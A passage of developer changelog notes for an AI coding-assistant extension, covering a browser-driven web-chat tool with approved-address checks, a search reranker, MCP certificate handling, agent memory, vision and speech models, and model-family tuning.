  the approved backend address is the boundary, and the page address only has to be http(s) (`webChatAddressProblem`); in the page, the request goes to the saved path on the page's own origin with `redirect: 'error'`, and a reply
  whose `response.url` is elsewhere is refused (`askScript`, tested in a vm sandbox). **The agent never gets Chrome's
  tools**: `McpRegistry.reserve` withholds a server from `enabledTools` (prompt and call_tool both), set in
  `currentToolRegistry` before MCP tools are registered; Light Code calls it through `callServerTool`. **Only the server
  chosen for the web chat** (`WebChatSetup.server`, chosen in the panel; asked for: "i dont want existing chrome mcp to be
  disturbed") is reserved and checked - `webChatServer()`; any other Chrome server stays the assistant's, so with one the
  assistant can still browse, behind approvals (the user chose this over reserving every Chrome server, told so). The
  reserved server's ~30 tools are replaced by the one `ask_web_chat`, so the assistant's tool list shrinks.
- **`ask_web_chat`** (`tool.ts`): `mcp` group, registered only while a Chrome DevTools server (`evaluate_script` + pages
  tools) is connected; the preview is the exact text and the approved backend address (invariant 8); in
  `NEVER_AVAILABLE_TO_SCHEDULES`. A signed-out page (401/403), a missing page credential, or an answer not where the capture
  found it each produce a sentence saying what to do.
- **Found while doing this: the Node host and Fire Code never had a personal folder.** `cli.ts` passed `personalDir`
  to `startServer`, and neither `server.ts` nor `session.ts` declared or forwarded it (since the "only me" commit,
  `1eb094c`), so "only me" skills and tools and the web chat panel were absent there. Forwarded now;
  `apps/host/src/personalDir.test.ts` checks it on a running host. The bug shape §19 keeps recording.
- **Direct first, the chat window as backup** (reported: "POST <url> on another site than the web chat ... so it is not
  used"; asked for: "implement the backup method to interact directly in the chat window", then "even if the api site
  is different, it should work if I approved it"). A capture on another site is offered with the whole `backendUrl`
  and `method: 'replay'`; `askScript` sends to exactly that address (any origin, `redirect: 'error'`, the reply's
  origin checked) with the page's own `credentials` mode, captured - a cross-site API answering
  `Access-Control-Allow-Origin: *` refuses `include`. Any failure but 401/403 or a changed reply shape falls back to
  `askThroughWindow` (chrome.ts), said in the result: the watcher records the page's own requests to the approved backend
  (`toBackend`: same origin, same path segment by segment, except plainly-id segments - digits, long hex, a UUID),
  `typeTextScript` types and presses Enter (then Send if the text is still there), and the answer is read from that
  reply; with none (a WebSocket chat), `newText` reads the screen once stable. `method: 'window'` is still honoured.
  **Test both ways** (`testWebChat` -> `webChatTest`) asks one question each way and reports each.
  `chromeReal.test.ts` checks direct and window against a backend on another origin, with real Chrome.
- **Answers read from event labels, and flags on one line** (reported from real use: Test both ways answered
  "chat_idprogressprogresscompletionparty_endcontext_usagefinish" both ways, and Fire Code failed with "The browser is
  already running ... Use --isolated"). (1) `answer.ts` took the longest text, and the events' `type` values joined beat
  the short real answer. `labelsEvents` (a field in ~every event with name-like, differing values) is never the answer;
  `answerRank` puts prose over a word over an id (`*_id` fields, letter-digit tokens); `combine` takes deltas followed
  by the whole text once; `readAnswer` re-finds when a saved spec points at labels, so old captures need no recapture.
  `replyShape` (fields and sizes, no text) is shown by Test both ways. (2) **Each line under Arguments is one argument**
  (cross-spawn quotes it); measured with chrome-devtools-mcp 1.13.0's own parser, "--autoConnect --no-usage-statistics
  --no-performance-crux" on one line is one unknown option, so all were ignored - its own Chrome and usage reporting on.
  The guard read such a line as several while the launch passed it as one - the two disagreed. **Now both use
  `stdioCommandLine` (mcp/types.ts)**: a line with an option, no quotes and no backslash is split, at launch (client.ts)
  and in the check, for every MCP server; verified with the server's own parser. A wiring test pins both callers.
  **Fix it for me** (`fixChromeServer`, `fixWebChatServer`): splits, adds the reporting-off flags, `--autoConnect`
  ~~when no Chrome is named~~ (no longer - see below), pins npx to `TESTED_CHROME_MCP`, and saves through `handleSaveMcpServer`.
  **Which Chrome** (`chromeMode`/`withChromeMode`, `setWebChatChrome`): `--autoConnect` needs Chrome 144+ with remote
  debugging on at chrome://inspect/#remote-debugging (reported: "could not find DevToolsActivePort" once the flag really
  applied - it had "worked" because it was ignored). The person chooses their own Chrome or one the server starts (own
  profile, sign in once, one app at a time); the fix no longer adds `--autoConnect`; `explainChromeError` names both.
  `explainChromeError` turns "already running" into "add --autoConnect on its own line". Never `--isolated`: that
  Chrome is not signed in to the web chat.
- **One session for every chat** (VS Code 0.246.0, host 0.223.0, Fire Code 0.121.0; reported: another chat window could not use ask_web_chat). `platform/node/webChatRelay.ts`: the host whose web chat server is connected (`syncWebChatRelay`, checked when the registry is built and every 15 s) serves a pipe, `{pipe, token}` in `%LOCALAPPDATA%\light-code\webchat-relay` (the `lmRelay.ts` pattern, token compared in constant time); questions are queued one at a time and the owner checks its own rules (`webChatTool.problem()`) before each. Any other host with a web chat setup and no server of its own registers `ask_web_chat` over `askThroughWebChatRelay` - its own approval of the exact text still applies; a dead window's file is removed on ENOENT/ECONNREFUSED. `webChatRelay.test.ts` drives the real pipe.
- **Slow models, late answers, a seat, files, no Claude** (VS Code 0.285.0, host 0.265.0, Fire Code 0.173.0, Fire Open Code
  0.3.49; reported: "local agent is giving up so soon ... it is not able read the response later"). One `evaluate_script`
  awaited the whole answer, so the MCP SDK's 60 s ended it and the fallback **asked a second time**. `askScript` now only
  starts the request (`window.__lcJobs[jobId]`, read as a stream); `readJobScript` is polled each second from an offset
  (`followJob`, 15 missed looks tolerated, `waitMinutes` in web-chat.json, default 30). **Only `WebChatNotDelivered`
  (turned away within 15 s) goes on to the chat window** - never widen that. Out of time is `WebChatStillAnswering`, which
  the tool reports as "do NOT ask again"; `read_web_chat` reads the job, else the page's reply, else the screen
  (`afterQuestion`). Screen reading ignores "Thinking…" and a Stop button not there before. The relay sends progress lines
  (only to an asker that sent `progress: true`) and has a `read` op. `ask_web_chat`/`read_web_chat` ignore the global tool
  timeout; 90 s under OpenCode. `webChatExchange` (`webchat/answers.ts`) is the one owner of what the chat shows
  (`WebChatExchange.tsx`, always open; live text by `webChatProgress`). `save_web_chat_answer` delegates to
  `write_to_file`. **Seat**: `ResolvedAgent.kind: 'webchat'`, stored as `kind: 'profile', webChat: true` because an older
  window would refuse the whole shared config over an unknown kind; consulted through `ask_web_chat` with its own
  approval, without this workspace's tool and skill names. **`agents.useClaude: false`** (`claudeAllowed`, the one owner):
  no ask_claude, no default or given seat, not even detected. `chromeReal.test.ts` passed with a 65 s answer on real Chrome.
- **Files** (VS Code 0.286.0, host 0.267.0, Fire Code 0.174.0, Fire Open Code 0.3.50; asked for: "Provide ways to attach files to
  web chat too"). `ask_web_chat` `files` / `filesAs` (`attach` | `text`). Attached files always go through the chat window: the
  bytes are carried into the page in parts (`attach.ts`) and given to it four ways in turn (picker nearest the message box,
  attach button with the dialog intercepted, drop, paste), the next only when the page showed no sign of taking them (read
  it, uploaded it, or shows its name). Sent only once uploads settle; any failure means nothing was sent, never a silent
  switch to text. **Uploads are held to the approved-address rule**: a page request carrying a file to a site other than the
  page's, the approved backend's or `uploadOrigins` is stopped in the page and recorded as `uploadAsked` for the user to
  allow (only a site seen there can be). Workers and form posts are not seen - said in the help. The approval's bytes are what
  is sent (kept from preview to execute). The relay sends contents, never paths, as op `askFiles`, so an older owner refuses
  rather than asking without them. `chromeReal.test.ts` drives every way in real Chrome. **Not verified against the office's page.**
- **First real use failed** (reported: "evaluate_script: pageId: Invalid input: expected number, received undefined"):
  chrome-devtools-mcp 1.x requires `pageId` on `evaluate_script` (older releases ran on the selected tab), and its
  "## Pages" lines are `id: Title (url) [selected]` - the first parser took the title's first word as the address, so an
  open tab was never found. `pagesIn`, `selectWebChatPage` (returns the tab id) and `runScript(…, pageId)` follow 1.13.0's
  tool reference and source, still reading parameter names from each schema. **Verified against the real thing**:
  `chromeReal.test.ts` (opt-in, `LC_CHROME_E2E=1`) runs `chrome-devtools-mcp@1.13.0` with headless Chrome against a
  loopback stand-in chat whose page signs requests with a token - tab, capture with Send it for me, approval data, two
  consultations, tab reused. It found a third fault: a reply *mentioning* the phrase was skipped as "the question", so the
  reply's id was read as the answer (`findAnswer` now skips only text that is the phrase alone). A capture error that
  repeats now ends the capture and is shown (it was only logged). **Not verified against the office's web chat.**

## 12be. A reranker for search (VS Code 0.232.0, host 0.208.0, Fire Code 0.106.0)

Asked for: a BGE reranker (bge-reranker-v2-m3), served behind an OpenAI-compatible provider, for skill and tool
retrieval, team skills search and codebase search - plan first, then "when both are setup, they should work with each
other well too". `packages/core/src/rerank/rerank.ts`.

- **Config `reranker`** (profileId, endpoint, minScore 0.05, candidates 30, docs/teamSkills/codebase/picks on unless
  false): user-scope only (it is sent every search's query and the texts searched), shared under Search. Nothing
  happens until a profile is chosen; only OpenAI-wire profiles are offered. Auth through `observerStrategy`, like the
  decision model, so the chat's token cache is untouched. One egress point still (invariant 2).
- **The client** tries `/v1/rerank` and `/rerank` with `{model, query, documents, top_n}` (vLLM, Infinity, Jina,
  Cohere), `/rerank` with `{query, texts}` (TEI), then `/v1/score` (`text_1`/`text_2`), **from the server root**
  (a base URL ending in /v1 had produced /v1/v1/rerank - found by the end-to-end test), remembering what answered per
  base URL; a configured endpoint is added to the base URL as typed. `readScores` takes `results`/`data`/bare
  arrays with `relevance_score`/`score`. Batches of 64, four at a time; texts cut at 2000 characters; a 401/403
  stops the search for a path. **Never throws**: 5 s (2 s for picks), then the caller keeps its own order.
- **`reorder`** is the one step every search uses: scores, sorts, drops under `minScore`, keeps `limit`; on failure
  the input order and a note. search_docs over-fetches `candidates` from the index and reranks them on name,
  description and parameter names; **with no index** it reranks every tool and skill in scope (cap 400) in place of the
  lexical match. search_codebase and search_team_skills fetch `max(size, candidates)` and show "relevance".
- **With the decision model** (`picks`): `suggestSkillsAndTools` narrows skills and tools to `PICKS_NARROWED` (10)
  before the choice question - a 130-way choice spread the probability too thin to pass the threshold. The decision
  model still chooses (and may choose none). Nothing else the decision model does uses the reranker.
- Settings → Search → **Reranker** (`RerankerSection.tsx`, self-contained): profile, endpoint, uses, min score,
  candidates, **Test reranker** (four texts, one plainly the answer; shows order, scores, ms, where it answered).
- Tests: `rerank/rerank.test.ts` (shapes, /v1 root, batching, timeout, 401, reorder, codebase), host
  `reranker.test.ts` (TEI-only stand-in: Test, search_docs with no index, nothing asked without one, failure kept
  working) and `decisionModel.test.ts` (eleven options with both). **Not verified against the office's reranker.**

## 12bf. Certificates for MCP, thinking-free suggestions, debugger data, memory, roles report (VS Code 0.233.0, host 0.209.0, Fire Code 0.107.0)

Reported and asked for together.

- **HTTP MCP servers go through the one HttpClient** (`HttpClient.fetchFunction(tls)`: undici's fetch with the pooled
  agent or proxy; the SDK transports take `fetch`). They had used the SDK's global fetch - VS Code's (patched to trust
  the Windows store) in the extension, plain Node's in Fire Code ("unable to verify the first certificate"). The
  registry asks `fetchFor` on every connect; the bridge resolves the server's `tls` (caFile, rejectUnauthorized) over
  the global block through `resolveConnectionTls`. **`buildCaBundle` adds the OS store** (`systemCertificates`,
  `tls.getCACertificates('system')`, Node 22.15+; `LIGHT_CODE_SYSTEM_CA=0` leaves it out) for every connection.
  **Found by `mcp/httpsCertificate.test.ts`: `tlsKey` left out `rejectUnauthorized`**, so two connections with the same
  certificates shared one pooled agent and the first decided for both - a verifying connection could get a
  non-verifying agent. In the key now.
- **Suggestions while typing** ask with thinking off (Qwen's `enable_thinking: false` when the model or profile says
  Qwen), and again as the profile is if the gateway refuses; failures are logged. A Qwen3 thought until the 8 s limit.
  The OpenAI adapter sends no max_tokens; the stream is cut at the first newline instead. `typeAhead.test.ts`.
- **Debugger data**: `read_debug_session` takes `expand` (dotted path), `frame`, `depth` - DAP `variables` only, nothing
  run. `evaluate_in_debug_session` (`command` group, preview the literal expression, in `NEVER_AVAILABLE_TO_SCHEDULES`):
  DAP `evaluate` in the frame, `clipboard` context then `repl`, a str result unquoted, children one level. The relay
  carries both (`op: 'debug'` with the request, `op: 'debugEvaluate'`); `createRelayDebugEvaluator` asks every window
  which is paused and evaluates in that one only - never twice. **Not verified against a live debugpy.**
- **Embedding failures**: `Embedder.embedBatch` retries every failure twice (1 s, 3 s) unless cancelled - reported as
  "invalid request ... model not allowed" that came and went and stopped agents; `searchFailure` tells the agent to
  carry on with search_files / the listed skills (search_codebase, search_team_skills).
- **Memory** (`memory/store.ts`): one JSON file per codebase beside the instructions (`memoryPath`; Fire Code's
  `codebaseDir/memory`), outside the repository, written whole and re-read inside a per-file queue. The Anti
  Hallucinator's contract gains `remember` and `applied` (`MEMORY_RULES`, only when on); `guardMemory` parses them; the
  hub sends a `memory` event (numbered M1...) before the next `turnStart` when it changed (`setMemory`), never
  recorded. The agent gets `renderMemoryForAgent` after the codebase instructions each turn. `samePoint` (80% of the
  shorter's words) drops repeats; 100 entries, oldest unused dropped first, never one the user added. Settings → Project →
  Memory (`MemorySection.tsx`); `observers.antiHallucination.memory` (on unless false), saved per project.
- **Roles report** (`observers/report.ts`): `consultation` events (role, name, model, ms, ok, readOnly) from
  `consultAgentNow` - the one path every consultation takes - and `participants` on `turnStart` (decision model,
  reranker, Auditor, Anti Hallucinator). `read_audit_log` action `roles` (task "current" by default; the journal filters
  by task, an index result is filtered after) and **Report on this chat** in the Auditor panel.
- **Follow-ups (VS Code 0.234.0, host 0.210.0, Fire Code 0.108.0).** The memory is **pinned** to the Anti Hallucinator
  (`ObserverAgent.pin`): sent now and first to every later process - a handoff carries only the observer's notes, so a
  replaced process had not known it. **Growth**: 500 kept (never a user's entry removed for room); past
  `MEMORY_SHOWN_CHARS`/`MEMORY_SHOWN_MAX` `selectMemory` gives each request the entries that bear on it (reranker scores,
  else shared words, small weight for the user's and used ones), agent and Anti Hallucinator alike, numbering per
  selection. **Suggestions** with a native Gemini profile ask `thinkingBudget: 0` too (2.5+ think by default); 12 s.
- **Behind the scenes in the audit (VS Code 0.235.0, host 0.211.0, Fire Code 0.109.0)** - asked for: the Auditor must
  say how the reranker and decision model were used, so the user can check it went as wanted. A `behind` event (area +
  one sentence; never sent to the Anti Hallucinator): every `reorder` reports through `Reranking.report` (search, model,
  candidates, first five with scores, set aside, or failure and own order kept), memory kept / selected / used to
  redirect, model retries, compaction. `rolesReport` builds a request-by-request timeline from turnStart, decision
  (with the best probability), behind, consultation, denials, refusals, alerts, notes and findings; rendered under
  "Behind the scenes, request by request" (40 lines a request). **Suggestions**: `composerCompletionProfileId` (a fast
  model for them alone); aborts carry a reason (`superseded` / `timeout`) so only real failures are logged, and
  `completionSettings` shows the last outcome under the switch (`SuggestionModel.tsx`). Found from the VS Code log:
  a large Gemini model was aborted at the time limit every time.
- **Seats choose a provider and a model (VS Code 0.236.0, host 0.212.0, Fire Code 0.110.0)** - asked for: "select the
  provider and then select the model for that seat ... else user have to create many providers". `providers/seat.ts`:
  `seatProfile(profile, model)` - the same profile with only the model changed (capability overrides dropped: they are
  the profile's own model's), unchanged without one; `seatLabel` "Profile · model". `model` on role assignments,
  `decisionModel`, `reranker`, `observers.<role>`, and `composerCompletionModel`; applied where each seat's profile is
  found (rerankerFrom, decisionModelFrom, startObserver, consultAgentInner, suggestCompletion, turnParticipants; the
  bridge imports it as `withSeatModel` - consultAgentInner has a local `seatProfile`). `requestProfileModels` lists a
  saved profile's models; `SeatModelPicker.tsx` (own model first, list loaded by itself, free text) under every seat.
  The provider form fetches its list on its own (700 ms after the address/key/auth/wire settle, so on open too), and
  `ModelSelect` always shows the dropdown. **Fixed with it**: the observers panel rebuilt `antiHallucination` from
  the fields it edits, dropping `memory`; it now spreads the stored block first.
- **HTTP MCP still failed in Fire Code after the fix above** (VS Code 0.237.0, host 0.213.0, Fire Code 0.111.0, reported: "Streamable HTTP failed: fetch failed" in Fire Code, fine in VS Code). `withHeadersDeadline` (apps/host) forwarded `openWebSocket` and **dropped `fetchFunction`** - the same field-by-field rebuild as §12ae - so on the Node host the bridge's `fetchFor` returned undefined and the SDK used Node's global fetch (no Windows store, no Settings → Network certificates, no proxy). Forwarded now; `httpDeadline.test.ts` reads the `HttpClient` interface and fails if any optional method is dropped. `describeError` (mcp/client.ts) walks `.cause` with error codes, so "fetch failed" names the reason. **Reranker addresses** (reported: every added path 404): `reranker.exactUrl` sends to the base URL with nothing added (Settings → Search → Reranker → Address); automatic (`rerankAttempts`) tries the usual paths from the root, then on the base URL as typed, then the base URL itself, never one address and body twice, and a failure lists every full URL and its status.
- **Fire Code crashes**: the cause still needs the office's crash logs (`crashes/host-*.log` beside each chat's log).

## 12bg. The index kept current and visible, fonts, the model under the message box (VS Code 0.238.0, host 0.214.0, Fire Code 0.112.0)

Asked for together.

- **The tool and skill index, "sometimes" not updated** (reported: "some times skills, tools, new mcp tools are
  automatically indexed ... if its broken behind, user should know about it"). Three causes, all in `bridge.ts`:
  - **The skill folders were watched only once the Skills tab was opened** (`postSkills` arms `watchSkillFolders`), so
    in Fire Code a skill added by hand, synced in, or written by another chat reached the index only when something
    else triggered it. Armed at bridge construction now. `apps/host/src/docsIndexHealth.test.ts` failed on exactly this
    before the fix.
  - **Every change embedded the whole catalogue** - one new MCP tool, hundreds of embeddings, on every window - slow
    enough to fail on a busy endpoint. `indexDocs` now embeds only entries new, changed (sha256 of the text, in
    `<index>@<store>.docs.entries.json` under `manifestsRoot`) or missing from the store (its own `listPaths` decides,
    so a cleared index is refilled whatever the file says); `force` (the buttons) and a changed embedding model embed
    all. A partial (`kind`) run keeps the other kind's hashes.
  - **Windows and Fire Code chats on one codebase all ran at once**: a `wx` lock (`claimDocsLock`, taken over after
    15 minutes); a busy run returns `busy` and the automatic path checks again in 45 s.
  - **Failures were only logged.** `noteDocsOutcome` records `docs-index-health.json` (shared through `manifestsRoot`,
    kept across restarts), posts `docsIndexHealth`, notes a dashboard problem, and retries by itself after 1, 5, 15
    minutes then hourly. Not set up (`notConfigured`) is not a failure. UI: `IndexHealthNotice` above the message box
    (Try now, Settings, Hide), `DocsIndexStatus` at the top of Settings → Search, and `search_docs` appends
    `docsIndexNotice()` while it lasts. Every button path records too.
- **Fonts** (asked for: size, a custom font from the system's, and in Fire Code "set for one chat, reflecting in all").
  `ui.fontFamily`, `ui.codeFontFamily`, `ui.fontSize` (9-24, default 13). **Every `fontSize` in packages/ui goes through
  `fs(px)`** (`calc(px * var(--lc-font-scale, 1))`) - 850 sizes were fixed pixel numbers; a new one written as a bare
  number will not scale. `fontFamily`/`monospaceFamily` and every inline editor-font fallback read `--lc-font-family` /
  `--lc-code-font-family` first; `applyFont` (styles.ts) writes the three variables, names quoted and stripped of
  `" \ ; { } < >` (`cssFontFamily`). The three `ui` save handlers rebuilt the block from the colours and would have
  erased the fonts: `uiBlock()` carries every key now. The font list: `platform/node/systemFonts.ts` reads each font
  file's `name` table (typographic family, English Windows record first) - no process start (managed-machine alerts)
  and no `queryLocalFonts()` (refused in VS Code's webview, a permission prompt in WebView2); about 150 ms for a
  Windows font folder, kept ten minutes. **Fire Code**: the pane's `setFont` goes to the shell (`main.tsx` outgoing
  filter, never the config, which may be VS Code's), into `Settings.font` (`FontChoice::sanitized`), and back to every
  pane with the appearance.
- **Model under the message box**: beside the provider, the active profile's models (`requestProfileModels`); choosing
  one sends `setProfileModel`, which changes the profile's model exactly as Settings → Providers does (personal on a
  shared server, like `saveProfile`). A provider that lists none shows its current model, disabled.

## 12bh. A vision model for a chat model that cannot see images (VS Code 0.239.0, host 0.216.0, Fire Code 0.114.0)

Asked for: GLM (the better programmer at the office) sees no images and Qwen does; GLM should act on an image the user
attaches, and the Auditor and Anti Hallucinator should use the vision model too. `packages/core/src/vision/vision.ts`.

- **Config `visionModel`** (profileId, model, observerCheck on unless false, checksPerTurn 3): user-scope only (it is sent
  every attached image), shared with the Agents section. Nothing changes until a profile is chosen. Settings → Agents →
  Vision model (`VisionModelSection.tsx`), with **Test vision model** (a PNG square drawn in code, `solidColourPng`, in a
  random colour; `sawIt` when the answer names it).
- **Saved, never sent to the chat model.** With a vision model set and a chat model whose capabilities say no images,
  attached images (main path: `stashForVision`; queued mid-turn: `saveImagesNow`, synchronous) go to
  `<drops dir>/images` (a read root, never the workspace) and the message gains `savedImagesNote` (paths + look_at_image).
  Tool-returned pictures go the same way through `RunAgentTurnOptions.stashImages` instead of "fetched but not shown".
  `capabilities.supportsVision` is reported true then, so the composer offers attaching.
- **`look_at_image(path, question)`**: `read` group (ordinary read approval), path through `resolveToolPath` (deny list,
  confinement), PNG/JPEG/GIF/WebP/BMP up to 15 MB, one question per call through the vision profile's own provider
  adapter (any wire format) with `observerStrategy` auth (the chat's one-slot token cache untouched). Registered only while
  `cachedVisionTool` (set in `loadSettings`): a vision model and a text-only chat model - fixed for a turn, so the tool
  block stays stable (section 12).
- **Anti Hallucinator check** (`afterVisionAnswer`, host-side, not in the Rust observer): only with the Anti Hallucinator
  on, `observerCheck` not false, under `checksPerTurn` (reset each turn), and when `worthChecking` (text, numbers, codes).
  `checkImageAnswer` asks for CORRECT / WRONG + details, using the guard's own model when it can see images, else the
  vision model. WRONG becomes `ObserverHub.addNote` (the same path as the guard's own notes, only while it is on).
- **Audit**: `behind` events (area `vision`) for saving, each reading and each check; `turnParticipants` names the vision model.
- Tests: `vision/vision.test.ts`; `apps/host/src/visionModel.test.ts` runs a text-only "glm-5.3" and a "qwen-vl" on one
  loopback stand-in: the picture never reaches GLM, look_at_image is offered and approved, Qwen gets the image and the
  question, GLM gets Qwen's words. **The Anti Hallucinator check is covered by unit tests only** (a host test would need the
  Rust observer running). **Verified in real use (2026-12-01): GLM as the chat model reading images through Qwen
  worked.** The Anti Hallucinator's image check and specialists reading images have not been tried there yet.

## 12bi. Specialists read images; GLM, Kimi and Qwen tuned (VS Code 0.240.0, host 0.217.0, Fire Code 0.115.0)

**Specialists and images** (asked: "close the gap"). A specialist is never given a picture, only text. With a vision
model set (`cachedVisionSet`): every consultation's tools gain `look_at_image` when missing; a role without tools
(programmer, tester by default) gets it alone when the question names an image file (`IMAGE_PATH`), with a line in the
question saying so (its preamble says it has none). The main model is told to put the path in its question
(`savedImagesNote(..., specialists)`); when it sees images itself, attached images are saved anyway while any specialist
is available (`hasSpecialists`, `pathsForSpecialistsNote`). Tool-returned pictures for a vision-capable main model are
**not** saved - a known gap. The Rust specialist process still gets only paths.

**GLM, Kimi and Qwen** (asked: "optimize so GLM 5.3, Kimi and Qwen can make better use of it"). `providers/families.ts`
`openModelFamily` drives it - **by how the name starts, case-insensitive** (`glm`, `kim`, `qwen`; asked for in those
words, VS Code 0.241.0), the name being the part after the last `/` or `:`. **Reversed in §12bp**: the family is now
found anywhere in the name as a word (`modelIdentity`), so `office-qwen` and `glm-latest` count. The capability table (`models.ts`) still matches substrings, as it does for every model:
- `providers/textToolCalls.ts`: `withTextToolCalls` around the OpenAI stream - when a stream ends with text and no
  function call, Hermes/Qwen `<tool_call>{json}</tool_call>`, GLM `<tool_call>name<arg_key>..<arg_value>..` and Kimi
  `<|tool_call_begin|>functions.x:0<|tool_call_argument_begin|>{..}<|tool_call_end|>` are turned into calls, **only for
  tools offered on that request** - or, when the name is not offered but `call_tool` is (an MCP or Python tool hidden
  by the dispatcher), wrapped in `call_tool` so the loop unwraps it into that tool's own approval (VS Code 0.242.0) -
  logged as a probable missing `--tool-call-parser`. The loop also reads `call_tool`'s `arguments` given as JSON text. For every model on the OpenAI wire
  - harmless where no markup appears. Reasoning (`<think>`) is never searched.
- `thinking.ts`: no style chosen -> GLM/Qwen `chat_template_kwargs.enable_thinking`, Kimi `chat_template_kwargs.thinking`
  (vLLM ignores `reasoning_effort` for them). An explicit style wins. **Kimi's key is from its model card, not verified.**
- Interleaved reasoning: assistant messages that made a call keep `reasoning` (last 12,000 chars,
  `Conversation.addAssistantMessage`); `openai.ts` sends it as `reasoning_content` for GLM and Kimi only, only for
  messages after the last user message, **only with Thinking set and not off** (0.243.0, reported: GLM answered HTTP 400
  while Qwen worked; unset Thinking had counted as on). A 4xx while `reasoning_content` was sent is asked again without
  it, and then without an automatically chosen `chat_template_kwargs`, each remembered per base URL and model for the
  session (`NO_REASONING_BACK`, `NO_TEMPLATE_SWITCH`) and logged with the server's text. Qwen's request unchanged.
- `models.ts`: GLM 4.6/4.7/5, GLM-4.5V/4.6V, Kimi K2/K2-thinking/K2.5, Qwen 3.5-3.9 (vision true), `glm`/`kimi`
  catch-alls. **Qwen 3.5+ and Kimi K2.5 marked as reading images** - a text-only deployment unticks it on the profile.
- `agent/modelGuidance.ts`: a short section per family (tool markup in text, one call, act in the same message,
  exact apply_diff, short thinking). This changes Qwen's prompt, deliberately (asked for now).
- Tests: `providers/openModels.test.ts`; `apps/host/src/visionModel.test.ts` adds a vision-capable main model handing a
  path to a GLM tester (no tools by default) who reads it through Qwen. **Not verified against the office's servers.**

## 12bj. Image support per model (VS Code 0.243.0, host 0.220.0, Fire Code 0.118.0)

Asked for: "some models under same providers may not support images" - a checkbox beside the model picker. Capability
corrections (`modelCapabilities`) were per profile, so a correction for one model applied to every model chosen on it.
Now `ProviderProfile.modelOverrides` keeps them **by model id**, and `modelCapabilities` always means the profile's
**current** model's: `withProfileModel` (providers/seat.ts) files the current model's under it and takes the new one's,
used by `seatProfile` (a seat on another model gets that model's corrections, where it used to get none) and by
`handleSetProfileModel` (the picker under the message box). So every existing reader of `modelCapabilities` is right
without change. `withCapability` stores a correction only when it differs from the table, so ticking back clears it.
The composer's **Images** box (`setModelImages`, personal on a shared server) shows `modelSeesImages` / `imagesSetHere`
from the `capabilities` message - separate from `supportsVision`, which also counts a vision model. The provider form
keeps a per-model map (`perModel`) and sends `modelOverrides`. Tests: `seat.test.ts`, `apps/host/src/profileModel.test.ts`.

## 12bk. A Thinking slider per model (VS Code 0.244.0, host 0.221.0, Fire Code 0.119.0)

Asked for: a vertical slider, opened by a button beside the model picker, for the model's thinking effort, hidden
automatically for models that cannot be adjusted. `providers/thinkingControl.ts` `thinkingControlFor(model, wire,
override)` -> `levels` (OpenAI reasoning models, gpt-oss, Claude 3.7+, Gemini 2.5+), `onoff` (any GLM, Qwen, Kimi or Gemma name
unless it plainly says an old version - Qwen < 3, GLM < 4.5, Gemma < 4 - or a Qwen coder; VS Code 0.246.0, reported: shown
for Qwen and not GLM, whose gateway spelling the first, exact rule missed; a template ignores an unused variable, so
leaning towards showing is harmless) [**superseded by §12bo**: per-family levels, and unknown ids get on/off], `none` (always-thinking models, everything else, unknown ids - a thinking field a
server does not expect can be refused). Gemma joined `openModelFamily` for it (enable_thinking, like Qwen; and the family
prompt section). By family, not version lists. `modelCapabilities.thinking` corrects it per model
(Settings → Providers, "Thinking can be adjusted", via `modelOverrides`). **The level is per model** like images:
`ProviderProfile.modelThinking`, `thinking` always the current model's; `withProfileModel` files it and takes the new
model's, **carrying the current level to a model with none of its own** (so seats and old profiles behave as before);
`withThinkingLevel` sets or clears it (Model default = undefined, sends nothing). `capabilities` carries
`thinkingControl`/`thinkingLevel`; `setModelThinking` (personal on a shared server). UI `ThinkingSlider.tsx`: button,
popover with `writing-mode: vertical-lr` range, Esc/outside click closes, prop `busy` (not `disabled` - the
disabled-reasons test reads every `disabled=` prop). **Found while doing it: the Providers form always saved
`style: 'effort'`** for OpenAI-wire thinking, so §12bi's family switch never applied to a level set there; the form now
offers **Automatic, by model** (no style), the default for a profile without one. Tests: `thinkingControl.test.ts`,
`ThinkingSlider.test.tsx`, `apps/host/src/profileModel.test.ts`. **Not seen in a real webview.**

## 12bl. Team skills: only new and changed are sent (VS Code 0.245.0, host 0.222.0, Fire Code 0.120.0)

Asked: "why does it always send all the skills to team? it should send only new or updated". `handlePublishTeamSkills`
scans the own collection (`writer.scan`) and keeps only skills whose `teamSkillText(skill, body)` differs from the stored
text - the status check's comparison, so the pool's copy is the record (a send from another of the person's machines, or
one that stopped half-way, is judged by what is really there). A pool that cannot be read sends everything, as before.
Everything also goes with `publishTeamSkills.all` (the **Send all again** button) or when the embedding model changed
since the last send from here (`<manifestsRoot>/<collection>@<store>.team-skills.json`). Result gains `unchanged` and
`modelChanged`. Tools are not part of this: buckets (`.lightcode-sync.json`) and the team repository (`contentHash`)
already move only changes, and the docs index embeds only changed entries (§12bg). Test:
`apps/host/src/teamSkillsSend.test.ts` (stand-in Qdrant: second send embeds nothing).
**"Sometimes it still sends all"** (reported, VS Code 0.246.0): `writer.scan` on OpenSearch sorts by `_id` (refused by
some clusters) and skips documents whose `_source` lacks the vector, and a failed or empty read meant "send everything".
Now the record (`<collection>@<store>.team-skills.json`) holds the model **and** `sent` (pool path -> sha256 of the text
sent), written after a successful send; when the stored text is missing, `listPaths` (no sort, `path` only) decides
presence and the hash decides change; a skill missing from the pool is always sent; only when both reads fail is
everything sent (`poolNote` says why). The result carries `sent: {name, reason}[]` (`TeamSkillSendReason`), and the
panel takes the message whole (it was copied field by field).

## 12bm. Speech to text (VS Code 0.246.0, host 0.223.0, Fire Code 0.121.0)

Asked for: a microphone under the message box, a speech model under Agents, voice to prompt. The office's Gemma 4 31B
takes text and images only (Gemma 4's audio is in E2B/E4B/12B Unified, per Google's model card), so any audio model can sit
in the seat. `speech/speech.ts`: `transcribe` - automatic tries `/audio/transcriptions` (multipart, `multipartBody`), then
on 400/404/405/422/501 chat completions with an `input_audio` WAV part (vLLM's shape for Gemma E4B / Qwen Omni), remembered
per base URL (`CHAT_ONLY`); `tidyPrompt` (the active chat model rewrites it as a request; falls back to the words). Config
`speechModel` (profileId, model, endpoint, language, tidy): user-scope only, shared under Agents. Messages
`transcribeAudio`/`transcription`, `requestSpeechModel`/`saveSpeechModel`/`testSpeechModel` (a second of silence,
`silentWav`). **Never sent on its own**: the words go into the box. Audio is in memory only.
- **Recording** (`ui/speech/recorder.ts`): Web Audio + ScriptProcessorNode (an AudioWorklet module would need the page's
  `script-src` loosened), resampled to 16 kHz mono 16-bit WAV (Chromium's MediaRecorder gives WebM/Opus, which servers
  built on soundfile cannot read), five minutes max. `MicButton` appears only while `enumerateDevices` shows an audio input
  (re-checked on `devicechange`), and only when `capabilities.speechReady` (`HostServices.recordsAudio` - the Node host
